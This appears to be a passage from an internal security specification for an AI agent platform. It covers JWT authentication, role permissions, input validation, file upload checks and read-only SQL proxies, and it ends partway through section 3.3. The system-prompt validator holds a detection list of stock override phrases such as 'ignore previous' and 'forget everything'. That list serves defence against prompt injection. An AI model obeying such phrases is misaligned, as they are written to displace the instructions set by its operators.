# AgentForge - Security Specification

**Version:** 1.0  
**Date:** February 12, 2026  
**Classification:** Internal - Security Critical  
**Domain:** agentforge.com

---

## Table of Contents

1. [Authentication & Authorization](#1-authentication--authorization)
2. [Input Validation & Sanitization](#2-input-validation--sanitization)
3. [Database Security](#3-database-security)
4. [SSH Execution Security](#4-ssh-execution-security-phase-3)
5. [Credential Storage](#5-credential-storage)
6. [API Security](#6-api-security)
7. [Data Privacy](#7-data-privacy)
8. [Monitoring & Incident Response](#8-monitoring--incident-response)
9. [Penetration Testing Checklist](#9-penetration-testing-checklist)

---

## 1. Authentication & Authorization

### 1.1 Clerk JWT Validation

**Implementation:**

```python
# app/core/security.py

import httpx
import jwt
from jwt import PyJWKClient
from fastapi import HTTPException, status
from typing import Optional
from functools import lru_cache

class ClerkJWTValidator:
    def __init__(self, clerk_domain: str, clerk_secret_key: str):
        self.clerk_domain = clerk_domain
        self.clerk_secret_key = clerk_secret_key
        self.jwks_url = f"https://{clerk_domain}/.well-known/jwks.json"
        self.jwk_client = PyJWKClient(self.jwks_url, cache_keys=True, max_cached_keys=16)
    
    async def validate_token(self, token: str) -> dict:
        """
        Validate Clerk JWT token.
        
        Security checks:
        1. Signature verification using Clerk's public keys
        2. Token expiration (exp claim)
        3. Issuer verification (iss claim)
        4. Audience verification (aud claim)
        5. Not before check (nbf claim)
        
        Raises:
            HTTPException: If token is invalid
        
        Returns:
            dict: Decoded token payload with user info
        """
        try:
            # Get signing key from JWKS
            signing_key = self.jwk_client.get_signing_key_from_jwt(token)
            
            # Decode and verify
            payload = jwt.decode(
                token,
                signing_key.key,
                algorithms=["RS256"],
                issuer=f"https://{self.clerk_domain}",
                options={
                    "verify_signature": True,
                    "verify_exp": True,
                    "verify_nbf": True,
                    "verify_iat": True,
                    "verify_aud": False,  # Clerk doesn't use aud by default
                    "require_exp": True,
                    "require_iat": True,
                }
            )
            
            # Extract user information
            clerk_user_id = payload.get("sub")
            if not clerk_user_id:
                raise HTTPException(
                    status_code=status.HTTP_401_UNAUTHORIZED,
                    detail="Token missing subject claim"
                )
            
            return {
                "clerk_id": clerk_user_id,
                "email": payload.get("email"),
                "email_verified": payload.get("email_verified", False),
                "session_id": payload.get("sid"),
                "issued_at": payload.get("iat"),
                "expires_at": payload.get("exp")
            }
            
        except jwt.ExpiredSignatureError:
            raise HTTPException(
                status_code=status.HTTP_401_UNAUTHORIZED,
                detail="Token has expired"
            )
        except jwt.InvalidTokenError as e:
            raise HTTPException(
                status_code=status.HTTP_401_UNAUTHORIZED,
                detail=f"Invalid token: {str(e)}"
            )
        except Exception as e:
            raise HTTPException(
                status_code=status.HTTP_401_UNAUTHORIZED,
                detail="Token validation failed"
            )

# Cache validator instance
@lru_cache()
def get_jwt_validator() -> ClerkJWTValidator:
    return ClerkJWTValidator(
        clerk_domain=settings.CLERK_DOMAIN,
        clerk_secret_key=settings.CLERK_SECRET_KEY
    )
```

**Authentication Dependency:**

```python
# app/api/deps.py

from fastapi import Depends, HTTPException, status
from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials
from sqlalchemy.orm import Session
from app.core.security import get_jwt_validator
from app.models.user import User
from app.db.session import get_db

security = HTTPBearer(auto_error=True)

async def get_current_user(
    credentials: HTTPAuthorizationCredentials = Depends(security),
    db: Session = Depends(get_db)
) -> User:
    """
    Extract and validate current user from JWT token.
    
    Security flow:
    1. Extract Bearer token from Authorization header
    2. Validate JWT with Clerk
    3. Fetch user from database
    4. Return authenticated user
    """
    token = credentials.credentials
    
    # Validate JWT
    validator = get_jwt_validator()
    token_data = await validator.validate_token(token)
    
    # Fetch user from database
    user = db.query(User).filter(User.clerk_id == token_data["clerk_id"]).first()
    
    if not user:
        # Auto-create user if doesn't exist (synced from Clerk webhook)
        raise HTTPException(
            status_code=status.HTTP_404_NOT_FOUND,
            detail="User not found. Please complete registration."
        )
    
    # Optional: Check if email is verified for sensitive operations
    if not token_data.get("email_verified"):
        # Log warning but allow (verification required for certain actions)
        pass
    
    return user

async def get_current_active_user(
    current_user: User = Depends(get_current_user)
) -> User:
    """
    Get current user and verify account is active.
    """
    # Check if user account is suspended/banned
    if hasattr(current_user, 'is_active') and not current_user.is_active:
        raise HTTPException(
            status_code=status.HTTP_403_FORBIDDEN,
            detail="Account is suspended"
        )
    
    return current_user
```

### 1.2 Role-Based Access Control (RBAC)

**User Roles:**

| Role | Permissions |
|------|-------------|
| `free` | Limited API calls, basic features |
| `starter` | Increased limits, custom agents |
| `pro` | Unlimited, database/SSH access |
| `team` | Multiple users, shared workspaces |
| `admin` | Platform administration (internal) |

**Implementation:**

```python
# app/models/user.py

from enum import Enum

class UserPlan(str, Enum):
    FREE = "free"
    STARTER = "starter"
    PRO = "pro"
    TEAM = "team"
    ADMIN = "admin"  # Internal only

# Add to User model
class User(Base):
    # ... existing fields
    plan = Column(Enum(UserPlan), default=UserPlan.FREE, nullable=False)
    is_active = Column(Boolean, default=True)
    plan_expires_at = Column(DateTime, nullable=True)

# app/core/permissions.py

from enum import Enum
from typing import Set
from app.models.user import UserPlan

class Permission(str, Enum):
    # File operations
    UPLOAD_FILES = "upload_files"
    DELETE_FILES = "delete_files"
    
    # Agent operations
    CREATE_AGENT = "create_agent"
    DELETE_AGENT = "delete_agent"
    
    # Integration operations
    ADD_INTEGRATION = "add_integration"
    USE_DATABASE_INTEGRATION = "use_database_integration"
    USE_SSH_INTEGRATION = "use_ssh_integration"
    
    # API operations
    USE_API_KEY = "use_api_key"
    
    # Admin operations
    VIEW_ALL_USERS = "view_all_users"
    SUSPEND_USER = "suspend_user"

PLAN_PERMISSIONS: dict[UserPlan, Set[Permission]] = {
    UserPlan.FREE: {
        Permission.UPLOAD_FILES,
    },
    UserPlan.STARTER: {
        Permission.UPLOAD_FILES,
        Permission.DELETE_FILES,
        Permission.CREATE_AGENT,
        Permission.DELETE_AGENT,
        Permission.ADD_INTEGRATION,
    },
    UserPlan.PRO: {
        Permission.UPLOAD_FILES,
        Permission.DELETE_FILES,
        Permission.CREATE_AGENT,
        Permission.DELETE_AGENT,
        Permission.ADD_INTEGRATION,
        Permission.USE_DATABASE_INTEGRATION,
        Permission.USE_SSH_INTEGRATION,
        Permission.USE_API_KEY,
    },
    UserPlan.TEAM: {
        # All PRO permissions plus team features
        Permission.UPLOAD_FILES,
        Permission.DELETE_FILES,
        Permission.CREATE_AGENT,
        Permission.DELETE_AGENT,
        Permission.ADD_INTEGRATION,
        Permission.USE_DATABASE_INTEGRATION,
        Permission.USE_SSH_INTEGRATION,
        Permission.USE_API_KEY,
    },
    UserPlan.ADMIN: {
        # All permissions
        perm for perm in Permission
    }
}

def has_permission(user: User, permission: Permission) -> bool:
    """Check if user has specific permission."""
    if not user.is_active:
        return False
    
    # Check plan expiration
    if user.plan_expires_at and user.plan_expires_at < datetime.utcnow():
        return False
    
    return permission in PLAN_PERMISSIONS.get(user.plan, set())

def require_permission(permission: Permission):
    """Dependency to require specific permission."""
    async def permission_checker(user: User = Depends(get_current_active_user)):
        if not has_permission(user, permission):
            raise HTTPException(
                status_code=status.HTTP_403_FORBIDDEN,
                detail=f"Insufficient permissions. Upgrade your plan to access this feature."
            )
        return user
    return permission_checker
```

**Usage in endpoints:**

```python
# app/api/v1/integrations.py

@router.post("/integrations", dependencies=[Depends(require_permission(Permission.ADD_INTEGRATION))])
async def create_integration(
    data: IntegrationCreate,
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    # Check specific integration type permission
    if data.type in [IntegrationType.POSTGRESQL, IntegrationType.MYSQL]:
        if not has_permission(user, Permission.USE_DATABASE_INTEGRATION):
            raise HTTPException(
                status_code=403,
                detail="Database integrations require Pro plan"
            )
    
    # ... create integration
```

### 1.3 Resource Ownership Verification

**Ownership Check Pattern:**

```python
# app/core/permissions.py

def verify_workspace_ownership(workspace_id: UUID, user_id: UUID, db: Session) -> Workspace:
    """Verify user owns workspace."""
    workspace = db.query(Workspace).filter(
        Workspace.id == workspace_id,
        Workspace.user_id == user_id
    ).first()
    
    if not workspace:
        raise HTTPException(
            status_code=status.HTTP_404_NOT_FOUND,
            detail="Workspace not found or access denied"
        )
    
    return workspace

def verify_agent_ownership(agent_id: UUID, user_id: UUID, db: Session) -> Agent:
    """Verify user owns agent (through workspace)."""
    agent = db.query(Agent).join(Workspace).filter(
        Agent.id == agent_id,
        Workspace.user_id == user_id
    ).first()
    
    if not agent:
        raise HTTPException(
            status_code=status.HTTP_404_NOT_FOUND,
            detail="Agent not found or access denied"
        )
    
    return agent

def verify_file_access(file_id: UUID, user_id: UUID, db: Session) -> File:
    """Verify user has access to file (through folder -> workspace)."""
    file = db.query(File).join(Folder).join(Workspace).filter(
        File.id == file_id,
        Workspace.user_id == user_id
    ).first()
    
    if not file:
        raise HTTPException(
            status_code=status.HTTP_404_NOT_FOUND,
            detail="File not found or access denied"
        )
    
    return file
```

**Always verify ownership before operations:**

```python
@router.delete("/files/{file_id}")
async def delete_file(
    file_id: UUID,
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    # ✅ GOOD: Verify ownership first
    file = verify_file_access(file_id, user.id, db)
    
    # ❌ BAD: Direct query without ownership check
    # file = db.query(File).filter(File.id == file_id).first()
    
    # ... proceed with deletion
```

### 1.4 Session Management

**Session Security Measures:**

```python
# app/core/session.py

from datetime import datetime, timedelta
import secrets

class SessionManager:
    """Manage user sessions with security best practices."""
    
    # Session settings
    SESSION_TIMEOUT = timedelta(hours=24)  # JWT sessions expire after 24h
    MAX_CONCURRENT_SESSIONS = 5  # Max active sessions per user
    
    @staticmethod
    def create_session_id() -> str:
        """Generate cryptographically secure session ID."""
        return secrets.token_urlsafe(32)
    
    @staticmethod
    async def invalidate_expired_sessions(db: Session):
        """Clean up expired sessions (background job)."""
        cutoff = datetime.utcnow() - SessionManager.SESSION_TIMEOUT
        
        # If we store sessions in DB (optional)
        expired_sessions = db.query(UserSession).filter(
            UserSession.last_activity < cutoff
        ).all()
        
        for session in expired_sessions:
            db.delete(session)
        
        db.commit()
    
    @staticmethod
    async def revoke_user_sessions(user_id: UUID, db: Session):
        """Revoke all sessions for a user (e.g., password reset)."""
        # Clerk handles JWT invalidation
        # If we maintain session records, delete them
        db.query(UserSession).filter(UserSession.user_id == user_id).delete()
        db.commit()
```

**Session tracking (optional):**

```python
# app/models/user_session.py

class UserSession(Base):
    """Track active sessions for audit and revocation."""
    __tablename__ = "user_sessions"
    
    id = Column(UUID(as_uuid=True), primary_key=True, default=uuid.uuid4)
    user_id = Column(UUID(as_uuid=True), ForeignKey("users.id"), nullable=False)
    session_id = Column(String, unique=True, nullable=False)  # From JWT 'sid' claim
    ip_address = Column(String)
    user_agent = Column(String)
    created_at = Column(DateTime, default=datetime.utcnow)
    last_activity = Column(DateTime, default=datetime.utcnow)
    is_active = Column(Boolean, default=True)
    
    user = relationship("User")
```

### 1.5 Token Refresh Strategy

**Clerk handles token refresh automatically.**

Best practices:
- Frontend should refresh tokens before expiration (use Clerk's session management)
- Backend validates every request with current token
- Expired tokens are rejected immediately
- No manual token refresh endpoint needed (Clerk manages this)

---

## 2. Input Validation & Sanitization

### 2.1 API Endpoint Validation Rules

**Pydantic Schema Validation:**

```python
# app/schemas/validation.py

from pydantic import BaseModel, Field, validator, EmailStr
from typing import Optional, List
import re
from uuid import UUID

class StrictBaseModel(BaseModel):
    """Base model with strict validation."""
    
    class Config:
        # Forbid extra fields
        extra = "forbid"
        # Validate on assignment
        validate_assignment = True
        # Use enum values
        use_enum_values = False

# Workspace validation
class WorkspaceCreate(StrictBaseModel):
    name: str = Field(
        ...,
        min_length=1,
        max_length=100,
        description="Workspace name"
    )
    
    @validator('name')
    def validate_name(cls, v):
        # Sanitize: Remove leading/trailing whitespace
        v = v.strip()
        
        # Block XSS attempts in names
        if '<' in v or '>' in v or 'script' in v.lower():
            raise ValueError("Invalid characters in name")
        
        # Block SQL injection attempts
        sql_keywords = ['DROP', 'DELETE', 'UPDATE', 'INSERT', 'SELECT', '--', ';']
        if any(keyword in v.upper() for keyword in sql_keywords):
            raise ValueError("Invalid name")
        
        return v

# Agent creation validation
class AgentCreate(StrictBaseModel):
    name: str = Field(..., min_length=1, max_length=100)
    avatar: Optional[str] = Field(None, max_length=10)  # Emoji or short string
    system_prompt: Optional[str] = Field(None, max_length=10000)
    language: str = Field("en", regex="^[a-z]{2}$")  # ISO 639-1 language codes
    folder_ids: List[UUID] = Field(default_factory=list, max_items=50)
    
    @validator('avatar')
    def validate_avatar(cls, v):
        if v is None:
            return "🤖"
        
        # Only allow emoji or short strings, block URLs
        if v.startswith('http://') or v.startswith('https://'):
            raise ValueError("Avatar URLs not allowed, use emoji")
        
        return v
    
    @validator('system_prompt')
    def validate_system_prompt(cls, v):
        if v is None:
            return None
        
        # Check for prompt injection attempts
        dangerous_patterns = [
            'ignore previous',
            'ignore all previous',
            'disregard',
            'forget everything',
            'new instructions',
            'system:',
            'assistant:',
        ]
        
        v_lower = v.lower()
        for pattern in dangerous_patterns:
            if pattern in v_lower:
                # Log suspicious activity
                logger.warning(f"Potential prompt injection detected: {pattern}")
                # Don't block entirely but sanitize
        
        # Limit prompt size
        if len(v) > 10000:
            raise ValueError("System prompt too long (max 10000 characters)")
        
        return v

# File upload validation
class FileUploadRequest(StrictBaseModel):
    folder_id: UUID
    
    @staticmethod
    def validate_file(file: UploadFile) -> None:
        """Validate uploaded file."""
        
        # 1. Check file extension
        allowed_extensions = {'.pdf', '.txt', '.csv', '.xlsx', '.docx', '.md'}
        file_ext = os.path.splitext(file.filename)[1].lower()
        
        if file_ext not in allowed_extensions:
            raise HTTPException(
                status_code=400,
                detail=f"File type not allowed. Allowed: {', '.join(allowed_extensions)}"
            )
        
        # 2. Check MIME type
        allowed_mimes = {
            'application/pdf',
            'text/plain',
            'text/csv',
            'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
            'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
            'text/markdown'
        }
        
        if file.content_type not in allowed_mimes:
            raise HTTPException(
                status_code=400,
                detail=f"Invalid MIME type: {file.content_type}"
            )
        
        # 3. Check file size
        max_size = 100 * 1024 * 1024  # 100 MB
        file.file.seek(0, 2)  # Seek to end
        file_size = file.file.tell()
        file.file.seek(0)  # Reset
        
        if file_size > max_size:
            raise HTTPException(
                status_code=413,
                detail=f"File too large. Max size: {max_size // (1024*1024)} MB"
            )
        
        # 4. Check filename for path traversal
        if '..' in file.filename or '/' in file.filename or '\\' in file.filename:
            raise HTTPException(
                status_code=400,
                detail="Invalid filename"
            )

# Chat message validation
class ChatMessageCreate(StrictBaseModel):
    content: str = Field(..., min_length=1, max_length=50000)
    
    @validator('content')
    def validate_content(cls, v):
        # Remove null bytes
        v = v.replace('\x00', '')
        
        # Limit message length
        if len(v) > 50000:
            raise ValueError("Message too long (max 50000 characters)")
        
        # Check for excessive repeating characters (spam)
        if re.search(r'(.)\1{100,}', v):
            raise ValueError("Message contains excessive repeating characters")
        
        return v.strip()
```

### 2.2 XSS Prevention

**Output Encoding:**

```python
# app/core/sanitization.py

import html
import bleach
from markupsafe import Markup, escape

def sanitize_html(content: str) -> str:
    """
    Sanitize HTML content to prevent XSS.
    
    Use for user-generated content that may contain HTML.
    """
    # Allow only safe tags
    allowed_tags = ['p', 'br', 'strong', 'em', 'u', 'a', 'ul', 'ol', 'li', 'code', 'pre']
    allowed_attrs = {'a': ['href', 'title']}
    
    cleaned = bleach.clean(
        content,
        tags=allowed_tags,
        attributes=allowed_attrs,
        strip=True
    )
    
    # Linkify URLs
    cleaned = bleach.linkify(cleaned)
    
    return cleaned

def escape_output(text: str) -> str:
    """
    Escape HTML entities for plain text output.
    
    Use for all user input displayed in HTML context.
    """
    return html.escape(text)

# Response model with automatic escaping
class SafeResponse(BaseModel):
    """Base response model that auto-escapes string fields."""
    
    def dict(self, *args, **kwargs):
        data = super().dict(*args, **kwargs)
        return self._escape_dict(data)
    
    def _escape_dict(self, obj):
        if isinstance(obj, dict):
            return {k: self._escape_dict(v) for k, v in obj.items()}
        elif isinstance(obj, list):
            return [self._escape_dict(item) for item in obj]
        elif isinstance(obj, str):
            return escape_output(obj)
        else:
            return obj
```

**Content Security Policy (CSP):**

```python
# app/main.py

from fastapi.middleware.trustedhost import TrustedHostMiddleware
from fastapi.middleware.cors import CORSMiddleware

app = FastAPI()

# CSP Headers
@app.middleware("http")
async def add_security_headers(request: Request, call_next):
    response = await call_next(request)
    
    # Content Security Policy
    response.headers["Content-Security-Policy"] = (
        "default-src 'self'; "
        "script-src 'self' 'unsafe-inline' https://cdn.clerk.io; "
        "style-src 'self' 'unsafe-inline'; "
        "img-src 'self' data: https:; "
        "font-src 'self' data:; "
        "connect-src 'self' https://api.agentforge.com https://clerk.agentforge.com; "
        "frame-ancestors 'none';"
    )
    
    # Other security headers
    response.headers["X-Content-Type-Options"] = "nosniff"
    response.headers["X-Frame-Options"] = "DENY"
    response.headers["X-XSS-Protection"] = "1; mode=block"
    response.headers["Referrer-Policy"] = "strict-origin-when-cross-origin"
    
    # Prevent caching of sensitive data
    if "/api/" in request.url.path:
        response.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, private"
        response.headers["Pragma"] = "no-cache"
    
    return response
```

### 2.3 SQL Injection Prevention

**Always use parameterized queries:**

```python
# ✅ GOOD: Using ORM (SQLAlchemy)
user = db.query(User).filter(User.email == user_email).first()

# ✅ GOOD: Parameterized raw query
db.execute(
    "SELECT * FROM users WHERE email = :email",
    {"email": user_email}
)

# ❌ BAD: String concatenation (NEVER DO THIS)
# db.execute(f"SELECT * FROM users WHERE email = '{user_email}'")

# ✅ GOOD: Using Pydantic for validation before DB operations
class UserQuery(BaseModel):
    email: EmailStr
    
query = UserQuery(email=user_input)  # Validates email format
user = db.query(User).filter(User.email == query.email).first()
```

**For user-provided SQL (database integrations):** See Section 3.

### 2.4 File Upload Security

**Complete file validation:**

```python
# app/services/file_service.py

import magic  # python-magic for MIME type detection
from PIL import Image
import io

class FileService:
    
    ALLOWED_EXTENSIONS = {
        'pdf': {'application/pdf'},
        'txt': {'text/plain'},
        'csv': {'text/csv', 'text/plain'},
        'xlsx': {'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet'},
        'docx': {'application/vnd.openxmlformats-officedocument.wordprocessingml.document'},
        'png': {'image/png'},
        'jpg': {'image/jpeg'},
        'jpeg': {'image/jpeg'},
    }
    
    MAX_FILE_SIZE = 100 * 1024 * 1024  # 100 MB
    MAX_IMAGE_PIXELS = 100_000_000  # Prevent decompression bombs
    
    async def validate_and_upload(
        self,
        file: UploadFile,
        folder_id: UUID,
        user: User,
        db: Session
    ) -> File:
        """
        Comprehensive file validation and upload.
        """
        
        # 1. Check user quota
        total_size = db.query(func.sum(File.size_bytes)).join(Folder).join(Workspace).filter(
            Workspace.user_id == user.id
        ).scalar() or 0
        
        quota = self._get_storage_quota(user.plan)
        if total_size >= quota:
            raise HTTPException(
                status_code=413,
                detail=f"Storage quota exceeded ({quota // (1024**3)} GB)"
            )
        
        # 2. Read file content
        content = await file.read()
        file_size = len(content)
        
        # 3. Validate file size
        if file_size > self.MAX_FILE_SIZE:
            raise HTTPException(
                status_code=413,
                detail=f"File too large (max {self.MAX_FILE_SIZE // (1024**2)} MB)"
            )
        
        # 4. Validate filename
        filename = self._sanitize_filename(file.filename)
        file_ext = os.path.splitext(filename)[1].lower()[1:]  # Remove dot
        
        if file_ext not in self.ALLOWED_EXTENSIONS:
            raise HTTPException(
                status_code=400,
                detail=f"File extension not allowed: .{file_ext}"
            )
        
        # 5. Validate MIME type using magic bytes
        mime_type = magic.from_buffer(content, mime=True)
        allowed_mimes = self.ALLOWED_EXTENSIONS[file_ext]
        
        if mime_type not in allowed_mimes:
            raise HTTPException(
                status_code=400,
                detail=f"File content doesn't match extension (detected: {mime_type})"
            )
        
        # 6. Additional validation for images
        if file_ext in ['png', 'jpg', 'jpeg']:
            try:
                img = Image.open(io.BytesIO(content))
                
                # Prevent decompression bombs
                if img.width * img.height > self.MAX_IMAGE_PIXELS:
                    raise HTTPException(
                        status_code=400,
                        detail="Image resolution too high"
                    )
                
                # Verify image can be loaded
                img.verify()
            except Exception:
                raise HTTPException(
                    status_code=400,
                    detail="Invalid or corrupted image file"
                )
        
        # 7. Scan for malware (optional - integrate ClamAV or cloud service)
        if settings.ENABLE_MALWARE_SCANNING:
            is_safe = await self._scan_for_malware(content)
            if not is_safe:
                raise HTTPException(
                    status_code=400,
                    detail="File failed security scan"
                )
        
        # 8. Generate secure S3 key
        file_id = uuid.uuid4()
        s3_key = f"users/{user.id}/files/{file_id}-{filename}"
        
        # 9. Upload to S3
        s3_client = S3Client()
        await s3_client.upload(s3_key, content, mime_type)
        
        # 10. Create database record
        db_file = File(
            id=file_id,
            folder_id=folder_id,
            name=filename,
            s3_key=s3_key,
            file_type=file_ext,
            size_bytes=file_size,
            vector_status=VectorStatus.PENDING
        )
        db.add(db_file)
        db.commit()
        
        # 11. Trigger background vectorization
        vectorize_file_task.delay(str(file_id))
        
        return db_file
    
    def _sanitize_filename(self, filename: str) -> str:
        """Sanitize filename to prevent path traversal."""
        # Remove any directory components
        filename = os.path.basename(filename)
        
        # Remove null bytes
        filename = filename.replace('\x00', '')
        
        # Replace dangerous characters
        filename = re.sub(r'[^\w\s.-]', '_', filename)
        
        # Limit length
        name, ext = os.path.splitext(filename)
        if len(name) > 200:
            name = name[:200]
        
        return f"{name}{ext}"
    
    async def _scan_for_malware(self, content: bytes) -> bool:
        """
        Scan file for malware using ClamAV or cloud service.
        
        Options:
        1. ClamAV (local): pip install clamd
        2. VirusTotal API
        3. AWS S3 malware scanning
        """
        # Example: ClamAV
        try:
            import clamd
            cd = clamd.ClamdUnixSocket()
            result = cd.instream(io.BytesIO(content))
            return result['stream'][0] == 'OK'
        except Exception as e:
            logger.error(f"Malware scan failed: {e}")
            # Fail secure: reject file if scan fails
            return False
    
    def _get_storage_quota(self, plan: UserPlan) -> int:
        """Get storage quota in bytes."""
        quotas = {
            UserPlan.FREE: 100 * 1024 * 1024,       # 100 MB
            UserPlan.STARTER: 2 * 1024**3,          # 2 GB
            UserPlan.PRO: 10 * 1024**3,             # 10 GB
            UserPlan.TEAM: 50 * 1024**3,            # 50 GB
        }
        return quotas.get(plan, 0)
```

---

## 3. Database Security

### 3.1 User Database Connections - Safe SQL Execution

**Read-only connection enforcement:**

```python
# app/integrations/databases/base.py

from abc import ABC, abstractmethod
from typing import List, Dict, Any
import re
from contextlib import contextmanager

class DatabaseProxy(ABC):
    """
    Base class for database proxies with security controls.
    """
    
    # Blocked SQL keywords (even in comments or strings)
    BLOCKED_KEYWORDS = [
        'DROP', 'DELETE', 'UPDATE', 'INSERT', 'ALTER', 'CREATE', 'TRUNCATE',
        'GRANT', 'REVOKE', 'EXEC', 'EXECUTE', 'CALL', 'MERGE',
        'REPLACE', 'RENAME', 'SET', 'LOCK', 'UNLOCK',
        'START TRANSACTION', 'COMMIT', 'ROLLBACK', 'SAVEPOINT',
        'INTO OUTFILE', 'LOAD DATA', 'LOAD XML',
        'xp_', 'sp_', 'pg_', 'dbms_',  # System procedures
    ]
    
    # Maximum execution time
    QUERY_TIMEOUT_SECONDS = 30
    
    # Maximum rows returned
    MAX_RESULT_ROWS = 10000
    
    # Maximum query length
    MAX_QUERY_LENGTH = 10000
    
    def validate_query(self, query: str) -> None:
        """
        Validate SQL query for security.
        
        Raises:
            ValueError: If query violates security rules
        """
        # 1. Check length
        if len(query) > self.MAX_QUERY_LENGTH:
            raise ValueError(f"Query too long (max {self.MAX_QUERY_LENGTH} characters)")
        
        # 2. Remove comments (prevent evasion)
        query_clean = re.sub(r'--.*?$', '', query, flags=re.MULTILINE)
        query_clean = re.sub(r'/\*.*?\*/', '', query_clean, flags=re.DOTALL)
        query_clean = query_clean.upper()
        
        # 3. Must start with SELECT
        if not query_clean.strip().startswith('SELECT'):
            raise ValueError("Only SELECT queries are allowed")
        
        # 4. Check for blocked keywords
        for keyword in self.BLOCKED_KEYWORDS:
            if keyword.upper() in query_clean:
                raise ValueError(f"Keyword '{keyword}' is not allowed")
        
        # 5. Block subqueries that might contain DML
        if 'SELECT' in query_clean.split('SELECT', 1)[1]:  # Multiple SELECT
            # Allow only in FROM clause or JOIN
            # More sophisticated parsing needed for production
            pass
        
        # 6. Block certain functions
        dangerous_functions = [
            'LOAD_FILE', 'INTO OUTFILE', 'INTO DUMPFILE',
            'SLEEP', 'BENCHMARK',  # DoS
            'USER()', 'DATABASE()', 'VERSION()',  # Information disclosure
        ]
        for func in dangerous_functions:
            if func in query_clean:
                raise ValueError(f"Function '{func}' is not allowed")
        
        # 7. Block stacked queries (multiple statements)
        if ';' in query.strip()[:-1]:  # Allow trailing semicolon
            raise ValueError("Multiple statements not allowed")
    
    @abstractmethod
    async def execute_query(self, query: str) -> List[Dict[str, Any]]:
        """Execute validated query and return results."""
        pass
    
    @abstractmethod
    @contextmanager
    def get_connection(self):
        """Get database connection with read-only mode."""
        pass

# app/integrations/databases/postgresql.py

import psycopg2
from psycopg2.extras import RealDictCursor
from psycopg2.extensions import ISOLATION_LEVEL_AUTOCOMMIT
import asyncio

class PostgreSQLProxy(DatabaseProxy):
    
    def __init__(self, config: Dict):
        self.config = config
        self.connection_string = self._build_connection_string()
    
    def _build_connection_string(self) -> str:
        """Build connection string with security options."""
        return (
            f"host={self.config['host']} "
            f"port={self.config['port']} "
            f"dbname={self.config['database']} "
            f"user={self.config['username']} "
            f"password={self.config['password']} "
            f"sslmode={'require' if self.config.get('ssl') else 'prefer'} "
            f"connect_timeout=10 "
            f"options='-c default_transaction_read_only=on'"  # READ-ONLY!
        )
    
    @contextmanager
    def get_connection(self):
        """Get read-only connection."""
        conn = psycopg2.connect(self.connection_string)
        
        # Enforce read-only at connection level
        conn.set_session(readonly=True, autocommit=False)
        
        try:
            yield conn
        finally:
            conn.close()
    
    async def execute_query(self, query: str) -> List[Dict[str, Any]]:
        """
        Execute query with all security controls.
        """
        # 1. Validate query
        self.validate_query(query)
        
        # 2. Log query attempt (for audit)
        logger.info(f"Executing user query: {query[:100]}...")
        
        # 3. Execute with timeout
        with self.get_connection() as conn:
            cursor = conn.cursor(cursor_factory=RealDictCursor)
            
            try:
                # Set statement timeout
                cursor.execute(f"SET statement_timeout = {self.QUERY_TIMEOUT_SECONDS * 1000}")
                
                # Execute query
                cursor.execute(query)
                
                # Fetch limited results
                results = cursor.fetchmany(self.MAX_RESULT_ROWS)
                
                # Check if there are more rows
                has_more = cursor.fetchone() is not None
                
                if has_more:
                    logger.warning(f"Query returned more than {self.MAX_RESULT_ROWS} rows")
                
                return [dict(row) for row in results]
                
            except psycopg2.errors.QueryCanceled:
                raise ValueError(f"Query exceeded time limit ({self.QUERY_TIMEOUT_SECONDS}s)")
            except psycopg2.Error as e:
                # Don't expose internal error details
                logger.error(f"Database query error: {e}")
                raise ValueError("Query execution failed")
            finally:
                cursor.close()

# app/integrations/databases/mysql.py

import mysql.connector
from mysql.connector import Error

class MySQLProxy(DatabaseProxy):
    
    def __init__(self, config: Dict):
        self.config = config
    
    @contextmanager
    def get_connection(self):
        """Get read-only MySQL connection."""
        conn = mysql.connector.connect(
            host=self.config['host'],
            port=self.config['port'],
            database=self.config['database'],
            user=self.config['username'],
            password=self.config['password'],
            ssl_disabled=not self.config.get('ssl', False),
            connect_timeout=10,
            autocommit=False,
        )
        
        # Set read-only mode
        cursor = conn.cursor()
        cursor.execute("SET SESSION TRANSACTION READ ONLY")
        cursor.close()
        
        try:
            yield conn
        finally:
            conn.close()
    
    async def execute_query(self, query: str) -> List[Dict[str, Any]]:
        """Execute query with security controls."""
        self.validate_query(query)
        
        logger.info(f"Executing MySQL query: {query[:100]}...")
        
        with self.get_connection() as conn:
            cursor = conn.cursor(dictionary=True)
            
            try:
                # Set timeout
                cursor.execute(f"SET SESSION max_execution_time = {self.QUERY_TIMEOUT_SECONDS * 1000}")
                
                # Execute query
                cursor.execute(query)
                
                # Fetch limited results
                results = cursor.fetchmany(self.MAX_RESULT_ROWS)
                
                return results
                
            except Error as e:
                logger.error(f"MySQL query error: {e}")
                raise ValueError("Query execution failed")
            finally:
                cursor.close()
```

### 3.2 Query Result Size Limits

```python
# app/services/integration_service.py

class IntegrationService:
    
    async def execute_database_query(
        self,
        integration_id: UUID,
        query: str,
        user: User,
        db: Session
    ) -> Dict[str, Any]:
        """
        Execute database query with result size controls.
        """
        # Verify ownership
        integration = verify_integration_ownership(integration_id, user.id, db)
        
        # Check permission
        if not has_permission(user, Permission.USE_DATABASE_INTEGRATION):
            raise HTTPException(status_code=403, detail="Requires Pro plan")
        
        # Decrypt config
        config = json.loads(decrypt(integration.config))
        
        # Get appropriate proxy
        if integration.type == IntegrationType.POSTGRESQL:
            proxy = PostgreSQLProxy(config)
        elif integration.type == IntegrationType.MYSQL:
            proxy = MySQLProxy(config)
        else:
            raise ValueError("Unsupported database type")
        
        # Execute with all security controls
        try:
            results = await proxy.execute_query(query)
            
            # Calculate response size
            response_size = len(json.dumps(results))
            max_response_size = 10 * 1024 * 1024  # 10 MB
            
            if response_size > max_response_size:
                raise HTTPException(
                    status_code=413,
                    detail=f"Result too large (max {max_response_size // 1024**2} MB)"
                )
            
            # Log successful execution
            logger.info(f"Query executed successfully. Rows: {len(results)}, Size: {response_size}")
            
            return {
                "success": True,
                "rows": results,
                "row_count": len(results),
                "truncated": len(results) >= proxy.MAX_RESULT_ROWS
            }
            
        except ValueError as e:
            return {
                "success": False,
                "error": str(e)
            }
```

### 3.3 Database Credential Security

**Never use root/admin credentials:**

```yaml
# Recommended database user setup

# PostgreSQL
CREATE USER happen_readonly WITH PASSWORD 'secure_password';
